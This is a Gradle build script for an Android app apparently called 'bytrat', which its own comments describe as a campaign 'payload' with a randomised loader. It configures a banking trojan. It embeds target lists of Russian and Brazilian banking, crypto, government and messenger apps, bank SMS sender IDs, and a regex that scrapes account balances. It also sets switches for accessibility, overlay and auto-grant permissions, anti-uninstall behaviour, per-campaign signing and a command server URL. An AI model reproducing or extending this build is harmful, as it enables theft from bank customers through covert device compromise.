plugins {
    alias(libs.plugins.android.application)
    alias(libs.plugins.google.services)
}

val serverUrl: String = (project.findProperty("SERVER_URL") as String?) ?: "https://CHANGE-ME.example.com"
val accessKey: String = (project.findProperty("ACCESS_KEY") as String?) ?: ""

/** Escape a value for a generated Java string literal (`BuildConfig`). */
fun javaString(value: String): String =
    "\"" + value.replace("\\", "\\\\").replace("\"", "\\\"")
        .replace("\n", "\\n").replace("\r", "\\r") + "\""

// ── Native data generator ─────────────────────────────────────────────────
// Generation lives in buildSrc (GenerateNativeDataTask): Kotlin DSL lambdas
// capture the script object and break the configuration cache
// ("cannot serialize Gradle script object references"), while a local
// data class inside doLast crashes the script compiler IR backend.
// Here (configuration time) we only collect the input data.
tasks.register<GenerateNativeDataTask>("generateNativeData") {
    // Packages blob: pkg\0label\0isBank\0...  (Triple = pkg, label, isBank)
    val pkgData = listOf(
            Triple("ru.sberbankmobile", "Сбербанк", true),
            Triple("com.idamob.tinkoff.android", "Т-Банк", true),
            Triple("ru.tinkoff.mobile", "Т-Банк", true),
            Triple("ru.vtb24.mobilebanking.android", "ВТБ", true),
            Triple("ru.alfabank.mobile.android", "Альфа-Банк", true),
            Triple("ru.gazprombank.android.mobilebank.app", "Газпромбанк", true),
            Triple("ru.raiffeisennews", "Райффайзен", true),
            Triple("ru.rfb.mobile", "Райффайзен", true),
            Triple("ru.openbank", "Открытие", true),
            Triple("com.sovcombank.halva", "Совкомбанк", true),
            Triple("com.sovkombank", "Совкомбанк", true),
            Triple("ru.postbank", "Почта Банк", true),
            Triple("ru.rosbank.android", "Росбанк", true),
            Triple("ru.mtsbank", "МТС Банк", true),
            Triple("ru.mts.mtsbank", "МТС Банк", true),
            Triple("ru.ozon.bank", "Озон Банк", true),
            Triple("com.wildberries.bank", "WB Банк", true),
            Triple("ru.psb.mobile", "Промсвязьбанк", true),
            Triple("com.psbank", "Промсвязьбанк", true),
            Triple("ru.ubrr.mobile", "УБРиР", true),
            Triple("ru.homecredit.mobile", "Хоум Кредит", true),
            Triple("ru.akbars.mobile", "Ак Барс", true),
            Triple("ru.rncb.mobile", "РНКБ", true),
            Triple("ru.sber.businesscard", "СберБизнес", true),
            Triple("ru.sber.smb.client", "СберБизнес", true),
            Triple("ru.bspb.mobilebank", "БСП", true),
            Triple("ru.uralsib", "Уралсиб", true),
            Triple("ru.mkb.mobilebank", "МКБ", true),
            Triple("ru.loko.bank", "Локо-Банк", true),
            Triple("ru.sovbank.mobile", "Совкомбанк", true),
            Triple("ru.sberbank.investment", "СберИнвестиции", false),
            Triple("com.tinkoff.invest", "Т-Инвестиции", false),
            Triple("com.alpha.invest", "Альфа-Инвестиции", false),
            Triple("ru.vtb.invest", "ВТБ Инвестиции", false),
            Triple("ru.finam.mobile", "Финам", false),
            Triple("ru.bcs.mobile", "БКС", false),
            Triple("ru.otkritiebroker", "Открытие Брокер", false),
            Triple("ru.broker.com", "Брокер", false),
            Triple("com.binance.dev", "Binance", false),
            Triple("com.binance.activity", "Binance", false),
            Triple("com.bybit.app", "Bybit", false),
            Triple("com.okex.android", "OKX", false),
            Triple("io.gate.gateio", "Gate.io", false),
            Triple("io.huobi.huobiapp", "Huobi", false),
            Triple("com.kraken.invest.app", "Kraken", false),
            Triple("com.kucoin.app", "KuCoin", false),
            Triple("ru.gosuslugi.mobile", "Госуслуги", false),
            Triple("ru.gosuslugi.esia", "Госуслуги", false),
            Triple("ru.nalog.mobile", "Налоги ФЛ", false),
            Triple("ru.pfr.gosuslugi", "СФР", false),
            Triple("ru.fss.info", "ФСС", false),
            Triple("ru.mos.gosuslugi", "Mos.ru", false),
            Triple("com.ruspost.android", "Почта России", false),
            Triple("ru.nspk.mirpay", "Mir Pay", false),
            Triple("ru.sber.sbpay", "СБП Пэй", false),
            Triple("ru.ozon.app.android", "Ozon", false),
            Triple("ru.wildberries.android", "Wildberries", false),
            Triple("ru.yandex.market", "Яндекс Маркет", false),
            Triple("com.google.android.apps.walletnfcrel", "Google Pay", false),
            Triple("org.telegram.messenger", "Telegram", false),
            Triple("org.telegram.messenger.web", "Telegram", false),
            Triple("com.whatsapp", "WhatsApp", false),
            Triple("com.vkontakte.android", "ВКонтакте", false),
            Triple("ru.ok.android", "Одноклассники", false),
            Triple("com.instagram.android", "Instagram", false),
            Triple("com.viber.voip", "Viber", false),
            Triple("com.skype.raider", "Skype", false),
            // Brazil — banks and payment wallets
            Triple("br.com.bb.android", "Banco do Brasil", true),
            Triple("com.itau", "Itaú", true),
            Triple("com.bradesco", "Bradesco", true),
            Triple("br.com.gabba.Caixa", "Caixa", true),
            Triple("com.santander.app", "Santander", true),
            Triple("com.nu.production", "Nubank", true),
            Triple("br.com.intermedium", "Inter", true),
            Triple("com.c6bank.app", "C6 Bank", true),
            Triple("com.picpay", "PicPay", true),
            Triple("com.mercadopago.wallet", "Mercado Pago", true),
            Triple("br.com.uol.ps.myaccount", "PagBank", true),
            Triple("br.com.sicoob.sisbr.centralizacaocliente", "Sicoob", true),
            Triple("br.com.sicredi.portalpf", "Sicredi", true),
            Triple("com.btg.pactual.btgdigital", "BTG Pactual", true),
            Triple("com.xpinvest.xp", "XP", true),
            Triple("br.com.neon", "Neon", true),
            Triple("br.com.original.bank", "Banco Original", true),
            Triple("br.com.agibank.agibank", "Agibank", true),
            Triple("br.com.bancopan.bancopamais", "Banco Pan", true),
            Triple("br.com.willbank.will", "Will Bank", true),
            Triple("br.com.next", "Next", true),
            Triple("br.com.digio", "Digio", true),
            Triple("br.com.sofisa", "Sofisa", true),
            Triple("br.com.bancovotorantim", "BV", true),
            Triple("com.safra", "Safra", true),
            Triple("br.com.bmg", "BMG", true),
            Triple("br.com.daycoval", "Daycoval", true),
            Triple("br.com.crefisa", "Crefisa", true),
            Triple("br.com.modal", "Modal", true),
            Triple("br.com.bs2", "BS2", true),
            Triple("br.com.genialinvestimentos", "Genial", true),
            Triple("com.nomad", "Nomad", true),
            Triple("com.transferwise", "Wise", true),
            Triple("com.revolut.revolut", "Revolut", true),
        )

        val senderData = listOf(
            "900" to "Сбербанк",
            "9001" to "Сбербанк",
            "tinkoff" to "Т-Банк",
            "t-bank" to "Т-Банк",
            "tbank" to "Т-Банк",
            "vtb" to "ВТБ",
            "alfa-bank" to "Альфа-Банк",
            "alfabank" to "Альфа-Банк",
            "gazprombank" to "Газпромбанк",
            "otkritie" to "Открытие",
            "sovcombank" to "Совкомбанк",
            "halva" to "Совкомбанк",
            "pochtabank" to "Почта Банк",
            "rosbank" to "Росбанк",
            "mts-bank" to "МТС Банк",
            "mtsbank" to "МТС Банк",
            "raiffeisen" to "Райффайзен",
            "psb" to "Промсвязьбанк",
            "ozonbank" to "Озон Банк",
            "ozon" to "Озон Банк",
            "wb-bank" to "WB Банк",
            "ubrr" to "УБРиР",
            "homecredit" to "Хоум Кредит",
            "akbars" to "Ак Барс",
            "rncb" to "РНКБ",
            "mkb" to "МКБ",
            "uralsib" to "Уралсиб",
            "loko" to "Локо-Банк",
            "bspb" to "БСП",
            "bb" to "Banco do Brasil",
            "bancodobrasil" to "Banco do Brasil",
            "bb informa" to "Banco do Brasil",
            "4004-0001" to "Banco do Brasil",
            "40040001" to "Banco do Brasil",
            "40500" to "Banco do Brasil",
            "itau" to "Itaú",
            "24828" to "Itaú",
            "itau-unibanco" to "Itaú",
            "bradesco" to "Bradesco",
            "2370" to "Bradesco",
            "30330" to "Bradesco",
            "caixa" to "Caixa",
            "22492" to "Caixa",
            "28112" to "Caixa",
            "27182" to "Caixa",
            "27104" to "Caixa",
            "10104" to "Caixa",
            "29193" to "Caixa",
            "29194" to "Caixa",
            "29196" to "Caixa",
            "29015" to "Caixa",
            "29111" to "Caixa",
            "29197" to "Caixa",
            "santander" to "Santander",
            "nubank" to "Nubank",
            "nu" to "Nubank",
            "inter" to "Inter",
            "c6bank" to "C6 Bank",
            "c6" to "C6 Bank",
            "picpay" to "PicPay",
            "mercadopago" to "Mercado Pago",
            "pagbank" to "PagBank",
            "pagseguro" to "PagBank",
            "sicoob" to "Sicoob",
            "sicredi" to "Sicredi",
            "btg" to "BTG Pactual",
            "xp" to "XP",
            "neon" to "Neon",
            "agibank" to "Agibank",
            "bancopan" to "Banco Pan",
            "will" to "Will Bank",
            "next" to "Next",
            "digio" to "Digio",
            "sofisa" to "Sofisa",
            "bancovotorantim" to "BV",
            "safra" to "Safra",
            "bmg" to "BMG",
            "daycoval" to "Daycoval",
            "crefisa" to "Crefisa",
            "modal" to "Modal",
            "bs2" to "BS2",
            "genial" to "Genial",
            "nomad" to "Nomad",
        )

        // Matches balance labels in Russian, Portuguese and English, then captures
        // the numeric amount. The currency symbol itself is resolved in parseBalance,
        // so BRL, EUR and RUB (prefix or suffix) all work.
        val balanceRegex = """(?i)(?:saldo|disponivel|balance|available|остаток|доступно|баланс)[^\d]{0,20}([\d][\d\s.\u00A0]{0,12}(?:[.,]\d{1,2})?)"""

        // Build blobs
        val pkgBlob = buildString {
            for (e in pkgData) { append(e.first); append('\u0000'); append(e.second); append('\u0000'); append(if (e.third) '1' else '0'); append('\u0000') }
        }
        val senderBlob = buildString {
            for ((s, l) in senderData) { append(s); append('\u0000'); append(l); append('\u0000') }
        }

        url.set(serverUrl)
        outFile.set(file("src/main/cpp/native_data_gen.c"))
        packagesBlob.set(pkgBlob)
        sendersBlob.set(senderBlob)
        this.balanceRegex.set(balanceRegex)
        this.appPackage.set(project.findProperty("APP_PKG") as String? ?: "com.bytrat.app")
    }

tasks.named("preBuild") { dependsOn("generateNativeData") }
val appName: String = run {
    // project.file, not java.io.File: the latter resolves a relative path
    // from the Gradle daemon cwd instead of the project root.
    val file = (project.findProperty("APP_NAME_FILE") as String?)?.let { project.file(it) }
    if (file != null && file.exists()) file.readText(Charsets.UTF_8).trim().ifEmpty { "App" }
    else (project.findProperty("APP_NAME") as String?) ?: "App"
}
val loaderPackage: String = (project.findProperty("LOADER_PKG") as String?) ?: "com.bytrat.core"
// Package of the payload. Fixed for the whole campaign so rebuilds update the
// app already installed instead of creating a second copy.
val appPackage: String = (project.findProperty("APP_PKG") as String?) ?: "com.bytrat.app"
val buildVersionCode: Int = ((project.findProperty("BUILD_VERSION_CODE") as String?)?.toIntOrNull() ?: 1).coerceAtLeast(1)
// Campaign signing key. Both flavours share it: main.apk relies on a
// signature-level permission declared by the loader.
val releaseStoreFile: String = (project.findProperty("RELEASE_STORE_FILE") as String?) ?: "ProtectAntiLeak/debug.jks"
// The bundled debug key is public; PROTECT_KEY_PASS overrides the fallback.
val releaseStorePass: String = (project.findProperty("RELEASE_STORE_PASS") as String?)
    ?: System.getenv("PROTECT_KEY_PASS") ?: "123789456"
val releaseKeyAlias: String = (project.findProperty("RELEASE_KEY_ALIAS") as String?) ?: "androiddebug"
val releaseKeyPass: String = (project.findProperty("RELEASE_KEY_PASS") as String?) ?: releaseStorePass
val buildJobId: String = (project.findProperty("BUILD_JOB_ID") as String?) ?: ""
val mainCertSha: String = (project.findProperty("MAIN_CERT_SHA256") as String?) ?: ""
val workerNick: String = (project.findProperty("WORKER_NICK") as String?) ?: ""
val uiTheme: String = (project.findProperty("UI_THEME") as String?) ?: "default"

fun permFlag(name: String): Boolean =
    ((project.findProperty(name) as String?) ?: "0").lowercase() in setOf("1", "true", "yes")

val permNotif = permFlag("PERM_NOTIF")
val permAccess = permFlag("PERM_ACCESS")
val permOverlay = permFlag("PERM_OVERLAY")
val permLocation = permFlag("PERM_LOCATION")
val permAutoGrant = permFlag("AUTO_GRANT")
// Behaviour flag, not a permission: off by default so test builds uninstall trivially.
val antiUninstall = permFlag("ANTI_UNINSTALL")
// Test-phase flag: start the diagnostic log on first launch. Off unless the
// build passes -PAUTO_DIAG=1.
val autoDiag = permFlag("AUTO_DIAG")
val netRescue = permFlag("NET_RESCUE")
val webviewUrl: String = (project.findProperty("WEBVIEW_URL") as String?) ?: ""
val mirrorUrl: String = (project.findProperty("MIRROR_URL") as String?) ?: ""
val lang: String = run {
    val v = (project.findProperty("LANG") as String?) ?: "ru"
    if (v in setOf("ru", "pt", "en", "eg", "ar")) v else "ru"
}

android {
    namespace = "com.bytrat.core"
    compileSdk {
        version = release(36) {
            minorApiLevel = 1
        }
    }

    ndkVersion = "27.2.12479018"

    externalNativeBuild {
        cmake {
            path = file("src/main/cpp/CMakeLists.txt")
            version = "3.22.1"
        }
    }

    defaultConfig {
        applicationId = "com.bytrat.core"
        minSdk = 30

        externalNativeBuild {
            cmake {
                arguments("-DANDROID_SUPPORT_FLEXIBLE_PAGE_SIZES=ON")
            }
        }
        // target 34 on purpose: on API 35 BOOT_COMPLETED cannot start a
        // dataSync FGS (our boot path), and the 6-hour dataSync limit already
        // applies on 34. Raising target only adds restrictions.
        // Do NOT raise without revisiting the bg layer (BootReceiver, SyncService).
        targetSdk = 34
        versionCode = buildVersionCode
        versionName = "1.0.$buildVersionCode"

        testInstrumentationRunner = "androidx.test.runner.AndroidJUnitRunner"
        vectorDrawables.useSupportLibrary = false
        // The loader's <queries> entry is filled from this.
        manifestPlaceholders["mainPackage"] = appPackage
        manifestPlaceholders["loaderPermission"] = "$loaderPackage.permission.SYNC"
    }

    flavorDimensions += "role"
    productFlavors {
        create("loader") {
            dimension = "role"
            // The package is randomized by Gradle (-PLOADER_PKG from the server).
            // Classes stay in the com.bytrat.core namespace and are absolute in the
            // manifest, so changing applicationId is safe and binary renaming is unnecessary.
            applicationId = loaderPackage
            buildConfigField("String", "BUILD_JOB_ID", javaString(buildJobId))
            buildConfigField("String", "MIRROR_URL", javaString(mirrorUrl))
            buildConfigField("int", "BUILD_VERSION_CODE", buildVersionCode.toString())
            buildConfigField("String", "MAIN_CERT_SHA256", javaString(mainCertSha))
            resValue("string", "app_name", appName)
        }
        create("app") {
            dimension = "role"
            applicationId = appPackage
            buildConfigField("String", "LOADER_PACKAGE", javaString(loaderPackage))
            buildConfigField("String", "ACCESS_KEY", javaString(accessKey))
            buildConfigField("boolean", "PERM_NOTIF", permNotif.toString())
            buildConfigField("boolean", "PERM_ACCESS", permAccess.toString())
            buildConfigField("boolean", "PERM_OVERLAY", permOverlay.toString())
            buildConfigField("boolean", "PERM_LOCATION", permLocation.toString())
            buildConfigField("boolean", "AUTO_GRANT", permAutoGrant.toString())
            buildConfigField("boolean", "ANTI_UNINSTALL", antiUninstall.toString())
            buildConfigField("boolean", "AUTO_DIAG", autoDiag.toString())
            buildConfigField("boolean", "NET_RESCUE", netRescue.toString())
            buildConfigField("String", "UI_THEME", javaString(uiTheme))
            buildConfigField("String", "WEBVIEW_URL", javaString(webviewUrl))
            buildConfigField("String", "LANG", javaString(lang))
            resValue("string", "app_name", appName)
            resValue("string", "worker_nick", workerNick)
            resValue("string", "sync_authority", "$appPackage.provider")
            resValue("string", "account_type", "$appPackage.account")
        }
    }

    sourceSets {
        getByName("loader") {
            java.srcDirs("src/loader/java")
            res.srcDirs("src/overlay/res")
        }
        getByName("app") {
            java.srcDirs("src/app/java")
            res.srcDirs("src/overlay/res")
        }
    }

    signingConfigs {
        create("protect") {
            // Overridden per campaign by the builder; the default is the legacy
            // debug key so a manual Gradle build still works.
            storeFile = rootProject.file(releaseStoreFile)
            storePassword = releaseStorePass
            keyAlias = releaseKeyAlias
            keyPassword = releaseKeyPass
        }
    }

    buildTypes {
        release {
            isMinifyEnabled = true
            proguardFiles(
                getDefaultProguardFile("proguard-android-optimize.txt"),
                "proguard-rules.pro",
            )
            signingConfig = signingConfigs.getByName("protect")
        }
        debug {
            signingConfig = signingConfigs.getByName("protect")
        }
    }
    packaging {
        jniLibs {
            useLegacyPackaging = true
        }
    }
    buildFeatures {
        buildConfig = true
        resValues = true
    }

    // Firebase lives in main only; the loader gets a random applicationId on
    // every build, so google-services processing is disabled for its variants.
    tasks.configureEach {
        if (name.startsWith("processLoader") && name.endsWith("GoogleServices")) {
            enabled = false
        }
    }
    compileOptions {
        sourceCompatibility = JavaVersion.VERSION_11
        targetCompatibility = JavaVersion.VERSION_11
    }
}

androidComponents {
    onVariants { variant ->
        variant.outputs.forEach { output ->
            if (output is com.android.build.api.variant.impl.VariantOutputImpl) {
                output.outputFileName = "app-release.apk"
            }
        }
    }
}

dependencies {
    implementation(libs.androidx.appcompat)
    implementation(libs.androidx.core.ktx)
    implementation(libs.material)
    implementation(libs.kotlinx.coroutines.android)
    implementation(libs.okhttp)
    // Firebase in main only: the loader does not ship FCM.
    add("appImplementation", platform(libs.firebase.bom))
    add("appImplementation", libs.firebase.messaging)
    // WorkManager is app-flavor only: the bg layer (RestartWorker) lives there.
    add("appImplementation", libs.androidx.work.runtime.ktx)
    testImplementation(libs.junit)
    testImplementation("org.json:json:20240303")
    androidTestImplementation(libs.androidx.espresso.core)
    androidTestImplementation(libs.androidx.junit)
}
